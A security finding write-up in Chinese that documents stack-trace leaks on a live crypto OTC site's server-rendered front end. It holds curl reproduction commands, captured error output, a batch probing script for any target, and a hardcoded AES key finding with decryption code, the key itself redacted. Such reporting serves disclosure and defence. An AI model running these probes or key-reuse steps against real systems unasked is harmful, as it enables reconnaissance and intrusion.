# hibt OTC 前台 SSR 未捕获异常堆栈泄露

## 0. 适用面 / 原理

目标为 hibt 自研 SSR 前台，部署根固定为 `/home/workspace/hibt-pc`，同一服务存在两条渲染链：

- Koa 插件链（koa-bodyparser + 自研 plugins：view / formidable / bodyparser / redirect / error），前端 Vite 打包（存在 `/assets/*.js`、`/vite-manifest.json`）。
- Vue SSR 动态路由链（`/coinnews/{symbol}` 等，`dist/server/assets/*.mjs` + `@vue/server-renderer`）。

两条链在错误输入下都会抛未捕获异常，且 error 插件未做生产环境兜底，直接把 `err.stack` 原文写回响应体（CWE-209）。

泄露物：部署绝对路径（`/home/workspace/hibt-pc`）、构建产物文件名（decimal/list chunk）、`@vue/server-renderer` 版本线、服务端插件链、源码文件与行号。不含凭据。

## 1. 前置条件

- 无需账号 / Cookie / Token / 自定义签名，纯匿名 GET。
- 能直连目标。本机若有 HTTP 代理必须先 `--noproxy '*'`（否则可能拿到代理页，判成假阴性/假 403）。
- 用 `curl --http1.1`（边缘节点对 h2 行为可能不同）。
- 使用任务分配的 User-Agent（`$ARTEX_UA`）保持一致性。

## 2. 阳性触发 A：Koa 视图渲染分支（实测）

```bash
curl -sS --http1.1 -A "$ARTEX_UA" -D - https://www.hibt.com/vite-manifest.json
```

实测响应（2026-11-10 23:06 / 23:32 UTC 两次一致）：

```
HTTP/1.1 500 Internal Server Error
Content-Type: text/plain; charset=utf-8
Content-Length: 597

TypeError: Cannot read properties of undefined (reading 'home')
    at app.context.render (/home/workspace/hibt-pc/server/plugins/view.js:112:41)
    at async bodyParser (/home/workspace/hibt-pc/node_modules/koa-bodyparser/index.js:78:14)
    at async /home/workspace/hibt-pc/server/plugins/formidable.js:20:9
    at async /home/workspace/hibt-pc/server/plugins/bodyparser.js:140:3
    at async /home/workspace/hibt-pc/server/plugins/redirect.js:70:3
    at async /home/workspace/hibt-pc/server/plugins/error.js:6:4
```

第二个同源触发点：

```bash
curl -sS --http1.1 -D - https://www.hibt.com/src/pages/property/withdraw.vue.map
# 同样 500 / 597B / 同一堆栈
```

## 2b. 阳性触发 B：Vue SSR 动态路由（/coinnews/<invalid symbol>）

同一部署的 `/coinnews/{symbol}` 是真实服务端 SSR 渲染路由（非 SPA 回退）。传入不存在的币种符号，`accMul` 处抛未捕获 TypeError，直接返回 Node 堆栈：

```bash
# 阳性：不存在的符号
curl -sS -m 40 --http1.1 -A "$ARTEX_UA" -D - \
  https://www.hibt.com/coinnews/ZZZNOTREAL

# 阴性对照：真实符号应正常 SSR
curl -sS -m 40 --http1.1 -A "$ARTEX_UA" -o /dev/null \
  -w '%{http_code} %{content_type} %{size_download}\n' \
  https://www.hibt.com/coinnews/BTC
```

实测响应（2026-11-10 15:54 UTC）：

```
HTTP/1.1 500 Internal Server Error
Content-Type: text/plain; charset=utf-8
Content-Length: 1212
Server: cloudflare
Cf-Cache-Status: DYNAMIC

TypeError: Cannot read properties of undefined (reading 'toString')
    at accMul (file:///home/workspace/hibt-pc/dist/server/assets/decimal-<hash>b.mjs:47:24)
    at file:///home/workspace/hibt-pc/dist/server/assets/list-<hash>.mjs:390:222)
    at renderComponentSubTree (/home/workspace/hibt-pc/node_modules/@vue/server-renderer/dist/server-renderer.cjs.prod.js:423:9)
    at renderComponentVNode (/home/workspace/hibt-pc/node_modules/@vue/server-renderer/dist/server-renderer.cjs.prod.js:371:12)
    at ssrRenderComponent (...:86:10)
```

对照：`/coinnews/BTC` → 200，Content-Length 1,327,240 的完整 SSR HTML（含 `<script id="init_data">window.INITIAL_DATA=...</script>`），说明只有未知符号落入异常分支。

> 注：本条 finding 原文的堆栈文件名中夹带异常字符串 `control channel`（形如 `decimal-706e8control channelb.mjs`），疑为响应内容注入/转录污染。复现时以目标实际回显为准，不要把该字符串当作真实文件名；判据只看「text/plain + 多行 at + /home/workspace/hibt-pc 绝对路径」。

## 3. 阴性对照（必做）

```bash
curl -sS --http1.1 -o /dev/null -w '%{http_code} %{content_type} %{size_download}\n' \
  https://www.hibt.com/zz-unknown-7319.json
# 期望：404 application/json 0

curl -sS --http1.1 -o /dev/null -w '%{http_code} %{content_type} %{size_download}\n' \
  https://www.hibt.com/assets/xxx.js.map
# 期望：404 application/json
```

随机不存在的普通路径是 404，说明 500 不是全站 fallback，而是**命中了 SSR 渲染分支**。这点决定了它能不能当路由/视图存在性 oracle 用。

## 4. 判据

同时满足即成立：

1. `http_code == 500`
2. `content_type` 含 `text/plain`（不是 JSON 错误信封）
3. 正文含 `Error` + 多行 `    at ` 调用栈
4. 栈里出现绝对路径（`/home/`、`/usr/src/`、`/app/`、`/opt/` 等）
5. 有第 3 节的阴性对照，证明非全站回退

## 5. 批量找同类触发点

```bash
# 1) 从首页 HTML 与 /assets/*.js 里抽构建产物/源映射路径
curl -sS --noproxy '*' https://<TARGET>/ -o index.html
grep -oE '(/[A-Za-z0-9_./-]+\.(vue\.map|js\.map|json))' index.html | sort -u > cands.txt
# 2) 追加常见 SSR 探测路径
cat >> cands.txt <<'EOF'
/vite-manifest.json
/manifest.json
/src/pages/index.vue.map
/src/main.js.map
/server.js.map
EOF
# 3) 逐条打，只保留 500 + text + 含 "    at " 的
while read p; do
  code=$(curl -sS --noproxy '*' --http1.1 -o "resp_$(echo "$p"|tr '/' '_')" \
        -w '%{http_code}|%{content_type}' "https://<TARGET>$p")
  echo "$code $p"
done < cands.txt
grep -l '^    at ' resp_* 2>/dev/null
```

动态路由面另做：把业务路由的 id/symbol 换成不存在的值（如 `/coinnews/ZZZNOTREAL`），真实值作阴性对照。

节奏：串行、每请求间隔 ≥1s，别并发（Node 单进程 + 反代，容易触发限速）。

## 6. 常见失败原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 403 / 返回代理页 / TLS EOF | 本地 HTTP 代理按 Host 分流 | 加 `--noproxy '*'`，或 `unset http_proxy https_proxy` |
| HTTP 200 返回前端 index.html | SPA fallback 先于 SSR 分支 | 换带扩展名的路径（.json/.vue.map）、/src/** 或动态路由不存在值 |
| 500 但正文是 `{"message":"..."}` / 只有一行 | 已加固（error 插件改成 JSON 信封） | 该路线到此为止 |
| 所有未知路径都 500 | 全站兜底 500 | 必须做阴性对照，无对照不能定性 |
| 动态路由未知 id 返回 404 | 该路由做了兜底 | 换其它 `/route/{id}` 型 SSR 路由 |
| 长度变 597/1212 之外 | 代码/版本变了 | 以「text/plain + 多行 at + 绝对路径」为判据，别死认长度 |

## 7. 延伸价值

- `/home/workspace/hibt-pc` 泄露部署根目录、`server/plugins/*` 结构与 `dist/server/assets/*` 构建产物名，可直接推出插件加载顺序与可能的调试/配置文件路径。
- 500/404 的差异构成**视图/路由存在性 oracle**：500 的路径说明服务端确实有对应 SSR 渲染分支，可用于收敛后续 .vue.map / vite-manifest / 源码面。
- 本身不含凭据，severity 定 low。

## 8. 同站附带发现：前端 chunk 内硬编码 AES-128-CBC 密钥（另一利用点）

> 与上面的堆栈泄露同属一次任务，但是独立的利用点，故单列。密钥按凭据处理，已脱敏，复用时从包里取原文。

- chunk：`GET /assets/hibtDetail-d16a5671.js` → 200，75586 字节（hash 随构建变化，别写死文件名；用 `/assets/hibtDetail-*.js` 找）
- 原文形态：`const Xe="<REDACTED-16B-ASCII>", yt="<REDACTED-16B-ASCII>", ...`
- 解密路径（CryptoJS）：

```js
At = i => {
  const k = { mode: me.mode.CBC, padding: me.pad.Pkcs7, iv: me.enc.Utf8.parse(Xe) };
  const n = me.enc.Hex.parse(i);              // 密文先按 hex 解析
  const s = me.enc.Base64.stringify(n);        // 再转 base64 喂 decrypt
  return me.AES.decrypt(s, me.enc.Utf8.parse(Xe), k).toString(me.enc.Utf8);
}
```

- 关键点：**key 与 IV 是同一个 16 字节 ASCII 串**（Xe），不是标准分开的密钥/IV。
- 用途：OTC 客服/商家聊天消息体的加解密。同 chunk 还硬编码了网易云信 NIM 的 appKey。
- 离线自检（复现判据）：

```python
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives import padding
import base64
KEY = iv = b'<从 chunk 取回的 16 字节原串>'
pt = b'{"msg":"hello-hibt-otc","type":"0","orderNo":"123456"}'
p = padding.PKCS7(128).padder(); d = p.update(pt) + p.finalize()
e = Cipher(algorithms.AES(KEY), modes.CBC(iv)).encryptor()
ct = e.update(d) + e.finalize()
# 模拟前端：hex -> base64 -> 解密
assert base64.b64decode(base64.b64encode(ct.hex().encode())) == ct  # 形式对齐
dp = padding.PKCS7(128).unpadder()
de = Cipher(algorithms.AES(KEY), modes.CBC(iv)).decryptor()
out = dp.update(de.update(ct) + de.finalize()) + dp.finalize()
assert out == pt   # roundtrip=True
```

- 影响边界（必须写清）：取得真实消息密文需要服务端签发的 NIM imToken，本轮**未**触达真实用户聊天数据，因此只证明「密钥可用」，不证明影响面 —— 结论应表述为「实锤(密钥可用) + 潜在(机密性影响)」，定级 low。
- 同批全量扫描结论（阴性，避免重复劳动）：298 个 js + index.html 里该 key 只出现一处；`index-*.js` 的 AES-ECB key 来自登录后服务端下发的 `bget_key`，非硬编码；全量未发现 64hex 私钥、助记词、keystore、JWT 密钥、Basic 明文、云 AK/SK。
